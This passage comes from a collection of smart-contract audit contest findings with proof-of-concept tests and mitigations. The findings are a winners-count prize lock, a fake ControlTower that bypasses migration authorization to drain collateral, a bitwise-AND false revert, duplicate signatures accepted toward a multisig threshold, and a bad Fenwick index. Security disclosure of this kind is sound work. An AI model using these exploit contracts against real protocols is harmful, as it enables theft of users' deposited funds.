- **The Oracle's Role is to Attest to Truth, Not Enforce Policy:** The UMA Optimistic Oracle correctly did its job. An assertion with a "top 2" list is factually truthful, even if the on-chain policy requires three winners. The oracle's purpose is to verify truthfulness, not to be aware of and enforce every dApp's specific local invariants.

- **On-Chain Rules Must Be Enforced On-Chain:** A secure protocol cannot delegate the enforcement of its core, on-chain rules to off-chain actors like challengers. Relying on external vigilance is not a reliable security boundary. The protocol's own contracts are the only place where its own rules can and must be definitively enforced before a state transition becomes irreversible.

- **The Point of Failure is Internal:** The vulnerability exists because the protocol accepts and finalizes a state (`Concluded`) that is fundamentally incompatible with its own reward logic. This is an internal contradiction that the contracts have the power to prevent but currently do not.

## Severity

### Likelihood
High. Once a session is `Ended`, any eligible asserter can trigger this vulnerability by submitting a **truthful but policy-incompatible** winners list. The oracle will resolve it as **True**, and the missing on-chain invariant checks allow `recordResults` and `concludeGame` to succeed. The cost and number of steps are minimal, and the scenario relies on normal protocol operation, not an oracle failure.

### Impact
All `claimRewards` calls will revert (e.g., with `NumberOfWinnersMismatch`), resulting in a **permanent lock** of the entire prize pool. After the game state is set to `Concluded`, there is **no on-chain repair path**, such as cancellation or re-recording results, to fix the state. The funds are irrecoverably stuck.

## Recommended Mitigation
Enforce all critical invariants **on-chain** inside `recordResults`, before winners are written to storage.

```solidity
// In DefaultSession.recordResults
uint256 expectedWinners = IRewardStrategy(rewardStrategy).numberOfWinners(sessionId);
require(assertion.winners.length == expectedWinners, "Winner count mismatch");

// Additional checks can be added here for defense-in-depth

winners[sessionId] = assertion.winners;
```


## Attack Scenario
1.  A game is configured with a policy requiring three winners (`numberOfWinners = 3`).
2.  The game ends. An eligible asserter calls `assertResults` with only **two** winners. This is still a factually truthful "top-2" list.
3.  No dispute is filed; the oracle resolves the assertion as **True**. The callback to `recordResults` records the two winners.
4.  `concludeGame` is called and succeeds because its check only requires *some* winners (`winners.length > 0`).
5.  Every subsequent `claimRewards` call reverts with `NumberOfWinnersMismatch` because `winners.length` (2) does not equal the policy of 3. The prize pool is permanently unclaimable.

## Proof of Concept
The test file `test/e2e/WinnersMismatchTest.t.sol` provides an end-to-end demonstration of this attack. The test confirms that after a truthful oracle resolution (`resolve(true)`), `recordResults` and `concludeGame` succeed, but all subsequent `claimRewards` calls revert with `NumberOfWinnersMismatch`, proving the permanent lock.


---

# [H] Arbitrary ControlTower in Migration Drains Collateral

- Contest: Sherlock USG Tangent Contest
- Finding Link: https://audits.sherlock.xyz/contests/1073/voting/719

## Summary

External migration functions trust a caller-supplied `ControlTower`. A malicious caller can pass a fake `ControlTower` that always approves them as a migrator, bypassing authorization and draining collateral.

## Root Cause
In [MarketCore.sol:594](https://github.com/sherlock-audit/2025-08-usg-tangent-0xPexy/blob/8516baf6e9be7297d56fed89fd04c556e88d91e8/tangent-contracts/src/USG/Market/abstract/MarketCore.sol#L594) there is a `_verifySenderMigrator` function that checks whether the caller is a privileged migrator. It depends on the `_controlTower.isPositionMigrator` function.

```solidity
    function _verifySenderMigrator(IControlTower _controlTower) internal view {
@>      require(_controlTower.isPositionMigrator(msg.sender), NotAMigratoor());
    }
```

However, this function can be called with an arbitrary `_controlTower` parameter in external `migrateFrom` and `migrateTo` in [MarketExternalActions.sol](https://github.com/sherlock-audit/2025-08-usg-tangent-0xPexy/blob/8516baf6e9be7297d56fed89fd04c556e88d91e8/tangent-contracts/src/USG/Market/abstract/MarketCore.sol#L599). The `isPositionMigrator` function can be manipulated in a malicious `ControlTower` that approves attacker to bypass the authorization.

```solidity
    function migrateFrom(
        // @audit This can be an arbitrary address
@>      IControlTower _controlTower,
        ...
    ) external nonReentrant updateRewards(account) returns (uint256) {
        (uint256 debtRepaid, uint256 newUserDebtShares) = _migrateFrom(_controlTower, account, collatToRemove, debtToRemove, debtToRepay, receiver);
        ...
    }

```
Although the intention might be using [Migratoor.sol](https://github.com/sherlock-audit/2025-08-usg-tangent-0xPexy/blob/8516baf6e9be7297d56fed89fd04c556e88d91e8/tangent-contracts/src/USG/Utilities/Migratoor.sol#L62) in migration that has `controlTower` in its internal state, the external migrate functions above can be called without any privilege.


## Internal Pre-conditions
Any market has collateral deposited.


## External Pre-conditions
None.

## Attack Path
1. Victim deposits collateral in a market.
2. Attacker deploys a fake `ControlTower` that returns `true` for `isPositionMigrator(attacker)`.
3. Attacker calls `migrateFrom` on the market to transfer victim collateral to themselves.
4. Optionally, attacker calls `migrateTo` on a market to mint "phantom" collateral (no real tokens) and then `withdraw` to drain real collateral.

## PoC

The test below shows bypassing authorization with a fake `ControlTower` to (a) drain a victim via `migrateFrom`, and (b) mint phantom collateral via `migrateTo` and withdraw real tokens.

```solidity
// test/unit/Migrator/MigrateExploitPoC.t.sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "../../contexts/MarketDeploymentContext.sol";

// Malicious: always claims the caller is a migrator
contract MaliciousControlTower is IControlTower {
    function isMarket(address) external pure returns (bool) {
        return false;
    }

    function isMarketCreator(address) external pure returns (bool) {
        return false;
    }

    function areContractsMarkets(address[] calldata) external pure returns (bool) {
        return false;
    }

    function isPegKeeper(address) external pure returns (bool) {
        return false;
    }

    function isPositionMigrator(address) external pure returns (bool) {
        return true;
    }

    function isIRCalculator(address) external pure returns (bool) {
        return false;
    }

    function isPauser(address) external pure returns (bool) {
        return false;
    }

    function feeTreasury() external pure returns (address) {
        return address(0);
    }

    function toggleMarket(address) external {}

    function getFeeTreasuryAndIsIRCalculator(address) external pure returns (address, bool) {
        return (address(0), false);
    }
}

contract MigrateExploitPoC is MarketDeploymentContext {
    IERC20Metadata public collatToken = AddrCurveStableLP.USDC_crvUSD;
    ConvexCrvLPMarket public marketFrom;
    ConvexCrvLPMarket public marketTo;

    uint256 constant collatIn = 100_000 ether;

    function setUp() public {
        marketFrom = deployConvexCurveLPMarket(collatToken, true);
        marketTo = deployConvexCurveLPMarket(collatToken, true);

        vm.startPrank(usr1);
        deal(address(collatToken), usr1, 2 * collatIn);

        collatToken.approve(address(marketFrom), MAX_UINT);
        collatToken.approve(address(marketTo), MAX_UINT);

        // Setup: deposit only (no borrow)
        marketFrom.deposit(usr1, collatIn);
        marketTo.deposit(usr1, collatIn);
        vm.stopPrank();
    }

    function test_audit_migrateFrom_fakeCT() external {
        // Attacker drains victim via fake control tower
        address attacker = makeAddr("attacker");

        assertEq(collatToken.balanceOf(attacker), 0, "attacker collateral before exploit should be 0");
        assertEq(marketFrom.collateralBalances(usr1), collatIn);
        assertEq(marketFrom.totalCollateral(), collatIn);

        MaliciousControlTower fakeCT = new MaliciousControlTower();

        vm.prank(attacker);
        // Call migrateFrom with a fake control tower
        marketFrom.migrateFrom(
            IControlTower(address(fakeCT)),
            usr1,
            collatIn,
            0,
            0,
            attacker // receiver of collateral
        );

        assertEq(collatToken.balanceOf(attacker), collatIn, "attacker drained collateral");
        assertEq(marketFrom.collateralBalances(usr1), 0);
        assertEq(marketFrom.totalCollateral(), 0);
    }

    function test_audit_migrateTo_fakeCT() external {
        // Attacker mints phantom collateral and withdraws real tokens
        address attacker = makeAddr("attacker");

        assertEq(collatToken.balanceOf(attacker), 0, "attacker collateral before exploit should be 0");
        assertEq(marketTo.collateralBalances(usr1), collatIn);
        assertEq(marketTo.totalCollateral(), collatIn);

        MaliciousControlTower fakeCT = new MaliciousControlTower();

        // Seed 1 wei to avoid Convex "Cannot stake 0" in _postDeposit
        deal(address(collatToken), address(marketTo), 1);

        vm.prank(attacker);
        marketTo.migrateTo(IControlTower(address(fakeCT)), attacker, collatIn, 0);

        // Phantom collateral is credited to attacker (no real tokens)
        assertEq(marketTo.collateralBalances(attacker), collatIn, "phantom collateral credited");

        // Attacker immediately withdraws real collateral
        vm.prank(attacker);
        marketTo.withdraw(collatIn);
        assertEq(collatToken.balanceOf(attacker), collatIn, "attacker withdrew real collateral");
    }
}

```

## Impact

Attackers can steal all user collateral from any market by bypassing authorization with a malicious ControlTower contract.

## Mitigation

- Verify against the market's stored `controlTower` only; do not accept a caller-supplied tower.
- Restrict `migrateFrom`/`migrateTo` to a trusted migrator contract (e.g., `Migratoor`).

---

# [M] Using Bitwise AND in `CLOB::_processLimitBidOrder` and `CLOB::_processLimitAskOrder` Causes False Reverts

- Contest: C4 GTE Spot CLOB and Router Contest

## Finding description and impact

### Root Cause

In `CLOB.sol` lines 503-504 and 544-545, the code uses a bitwise AND operator (`&`) instead of logical OR (`||`):

```solidity
// _processLimitBidOrder
if (baseTokenAmountReceived != quoteTokenAmountSent && 
    baseTokenAmountReceived & quoteTokenAmountSent == 0) {
    revert ZeroCostTrade();
}

// _processLimitAskOrder  
if (baseTokenAmountSent != quoteTokenAmountReceived &&
    baseTokenAmountSent & quoteTokenAmountReceived == 0) {
    revert ZeroCostTrade();
}
```

The intent is to prevent zero-cost trades where one side receives tokens without sending any. However, the bitwise `&` operator causes false positives when legitimate trade amounts have no overlapping bits (e.g., 256 & 255 = 0).

### Impact

The condition treats any two matched amounts with disjoint 1-bits as zero-cost trades. This affects ALL limit order matching (both partial and full matches), while fill orders remain unaffected as they use different validation logic.

The bug is deterministically reproducible. When matched base amount is a power-of-two (2^k) and matched quote is any value < 2^k, the bitwise AND equals zero by construction, triggering a false `ZeroCostTrade()` revert. Examples include:
- base = 256, quote ∈ {1..255} → all revert
- base = 512, quote ∈ {1..511} → all revert
- base = 1024, quote ∈ {1..1023} → all revert

Beyond power-of-two cases, any amounts with no overlapping bits trigger the bug (e.g., 40 & 21 = 0b101000 & 0b010101 = 0).

This causes legitimate trades to fail with a misleading error, damaging user experience and market efficiency. Traders, especially algorithmic ones using round numbers, will encounter unexplained failures.

## Recommended mitigation steps

Replace the faulty condition with proper OR logic:

```solidity
// _processLimitBidOrder
if (baseTokenAmountReceived == 0 || quoteTokenAmountSent == 0) {
    revert ZeroCostTrade();
}

// _processLimitAskOrder
if (baseTokenAmountSent == 0 || quoteTokenAmountReceived == 0) {
    revert ZeroCostTrade();
}
```

Remove the `!=` comparison as it's meaningless between different token units.

## PoC

The following PoC demonstrates the bug in the limit order path where it actually occurs:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import {PoCTestBase} from "./PoCTestBase.t.sol";

import {Test, console} from "forge-std/Test.sol";
import {CLOBTestBase} from "../clob/utils/CLOBTestBase.sol";
import {ICLOB} from "contracts/clob/ICLOB.sol";
import {CLOB} from "contracts/clob/CLOB.sol";
import {Side} from "contracts/clob/types/Order.sol";

contract PoC is CLOBTestBase {
    function test_submissionValidity() public {
        // Setup: Relax settings to trigger the bug
        vm.startPrank(address(clobManager));
        clob.setTickSize(1);                      // 1 wei price increments
        clob.setMinLimitOrderAmountInBase(100);   // Minimum allowed
        vm.stopPrank();

        // Price = 255/256 * 1e18 (triggers 256 & 255 = 0)
        uint256 price = (255 * 1e18) / 256;

        address maker = users[0];
        address taker = users[1];

        // 1) Maker posts ASK: 256 base @ price
        setupOrder(Side.SELL, maker, 256, price);

        // 2) Taker posts BID: 256 base @ price (will match and trigger bug)
        setupTokens(Side.BUY, taker, 256, price, true);

        ICLOB.PostLimitOrderArgs memory bidArgs = ICLOB.PostLimitOrderArgs({
            amountInBase: 256,
            clientOrderId: 0,
            price: price,
            cancelTimestamp: 0,
            side: Side.BUY,
            limitOrderType: ICLOB.LimitOrderType.GOOD_TILL_CANCELLED
        });

        // Execute and expect ZeroCostTrade revert
        vm.expectRevert(CLOB.ZeroCostTrade.selector);
        vm.prank(taker);
        clob.postLimitOrder(taker, bidArgs);

        // The bug occurs because in _processLimitBidOrder:
        // baseTokenAmountReceived = 256
        // quoteTokenAmountSent = 255  
        // (256 != 255) && (256 & 255 == 0) => true => false revert!
    }
}
```

Output: Transaction reverts with `ZeroCostTrade()` despite being a legitimate trade of 256 base for 255 quote tokens.

---

# [H] Attacker will bypass consensus and drain funds by reusing a single valid signature

- Contest: Sherlock Mellow Flexible Vaults Contest
- Finding Link: https://github.com/sherlock-audit/2025-07-mellow-flexible-vaults-judging/issues/500

## Summary
- The failure to prevent duplicate signatures in `Consensus.checkSignatures` will cause a complete loss of funds for any connected module (like `SignatureQueue`) as an attacker will bypass the multi-sig threshold by reusing a single valid signature multiple times.

## Root Cause
- In `Consensus.sol:26`, the `checkSignatures` function iterates through an array of signatures to validate them. However, it fails to track which signers have already been used within the same call. This allows an attacker to submit an array containing the same valid signature multiple times, with each instance being counted towards the threshold. This fundamentally breaks the multi-signature security assumption, effectively reducing it to a 1-of-N scheme.

## Internal Pre-conditions
- A Consensus contract is configured with a threshold greater than 1.
- An attacker obtains a single valid signature from a registered signer for a specific hash (e.g., a malicious Order).

## External Pre-conditions
- None.

## Attack Path
1) Assume a SignatureQueue is protected by a Consensus contract with threshold = 3.
2) An attacker obtains one valid signature (sigA) from a legitimate signer (signerA) for a malicious Order designed to drain the vault.
3) The attacker calls `SignatureQueue.redeem()` with the malicious Order.
4) For the signatures parameter, the attacker provides an array containing the same signature three times: [sigA, sigA, sigA].
5) The `validateOrder` function in the queue calls `Consensus.checkSignatures`.
6) The `checkSignatures` function loops three times. Each time, it validates `sigA` as a valid signature from `signerA` and increments its internal count.
7) The function incorrectly returns true as the count meets the threshold. The malicious redeem order is executed, and funds are stolen.

## Impact
- An attacker can drain nearly 100 % of the vault’s assets in a single transaction by submitting the same valid signature multiple times to satisfy the threshold.

## PoC
- Add the following in the Consensus.t.sol.

```solidity
function test_audit_dupSig() public {
        Consensus consensus = _createConsensus();
        uint256 pk1 = uint256(keccak256("private key 1"));
        uint256 pk2 = uint256(keccak256("private key 2"));
        uint256 pk3 = uint256(keccak256("private key 3"));
        address s1 = vm.addr(pk1);
        address s2 = vm.addr(pk2);
        address s3 = vm.addr(pk3);

        vm.startPrank(admin);
        consensus.addSigner(s1, 1, IConsensus.SignatureType.EIP712);
        consensus.addSigner(s2, 1, IConsensus.SignatureType.EIP712);
        consensus.addSigner(s3, 1, IConsensus.SignatureType.EIP712);
        vm.stopPrank();

        bytes memory sig = _sign(dummyHash, pk1);
        IConsensus.Signature[] memory signatures = new IConsensus.Signature[](
            3
        );
        signatures[0] = IConsensus.Signature({signer: s1, signature: sig});
        signatures[1] = IConsensus.Signature({signer: s1, signature: sig});
        signatures[2] = IConsensus.Signature({signer: s1, signature: sig});

        assertTrue(consensus.checkSignatures(dummyHash, signatures));

        consensus.requireValidSignatures(dummyHash, signatures);
}
```

## Mitigation
- No response

---

# [M] `cancelDepositRequest` will lock user deposits and corrupt queue state

- Contest: Sherlock Mellow Flexible Vaults Contest
- Finding Link: https://github.com/sherlock-audit/2025-07-mellow-flexible-vaults-judging/issues/468

## Summary
- The incorrect index calculation in `cancelDepositRequest` will cause a denial of service and potential fund lock for users as the function will fail when a user attempts to cancel a deposit, because it incorrectly uses a price value as a Fenwick tree index.

## Root Cause
- In `DepositQueue.sol:107`, the code retrieves the latest price checkpoint via `(bool exists, uint32 timestamp, uint256 index) = $.prices.latestCheckpoint();`. According to the `Checkpoints.sol:512` library, the third return value (`_value`) is the checkpoint's value (the price), which is incorrectly assigned to a variable named `index`. Subsequently, at line 114, this `index` variable (containing the price) is used in `$.requests.modify(index, -int256(assets));` to update the Fenwick tree. This causes an `IndexOutOfBounds` error and reverts the transaction, as the price is not a valid index for the tree.

## Internal Pre-conditions
- A user has a pending deposit request in the DepositQueue.
- The deposit request is not yet claimable (i.e., no oracle report has been processed for its timestamp).

## External Pre-conditions
- None.

## Attack Path
1) A user calls `deposit()` to create a deposit request.
2) Before the request becomes claimable, the user calls `cancelDepositRequest()`.
3) The function incorrectly fetches a price from `$.prices.latestCheckpoint()` into the `index` variable.
4) The function then attempts to update the Fenwick tree using this price as an index: `$.requests.modify(index, -int256(assets));`.
5) Since the price is typically a large number (e.g., `1e18`), the call reverts with an `IndexOutOfBounds` error.
6) The user's cancellation fails, and their funds remain locked in the queue until they become claimable.

## Impact
- Denial of Service: The cancelDepositRequest function is unusable, preventing users from withdrawing their pending deposits.
- Temporary Fund Lock: Users' assets are locked in the contract until an oracle report makes them claimable. If no report is processed for that period, the funds could be locked indefinitely.
- Potential State Corruption: In the unlikely scenario that the price value falls within the Fenwick tree's bounds, it would corrupt an unrelated slot, leading to incorrect accounting for all deposits in that batch.

## PoC
- The failing test case testCancelDepositRequest() in test/unit/queues/DepositQueue.t.sol demonstrates this vulnerability.
- Make sure to add vm.warp in pushReport.

```solidity
    function pushReport(Oracle oracle, IOracle.Report memory report) internal {
        IOracle.Report[] memory reports = new IOracle.Report[](1);
        reports[0] = report;
        vm.warp(block.timestamp + 1 hours); // to prevent arithemtic panic
        vm.startPrank(vaultAdmin);
        oracle.submitReports(reports);
        try oracle.acceptReport(asset, report.priceD18, uint32(block.timestamp)) {}
        catch (bytes memory) {
            /// @dev catch case if report is not suspicious
        }
        vm.stopPrank();
    }
```

Ran 1 test for test/unit/queues/DepositQueue.t.sol:DepositQueueTest
[FAIL: IndexOutOfBounds()] testCancelDepositRequest() (gas: 38391281)

## Mitigation
- No response
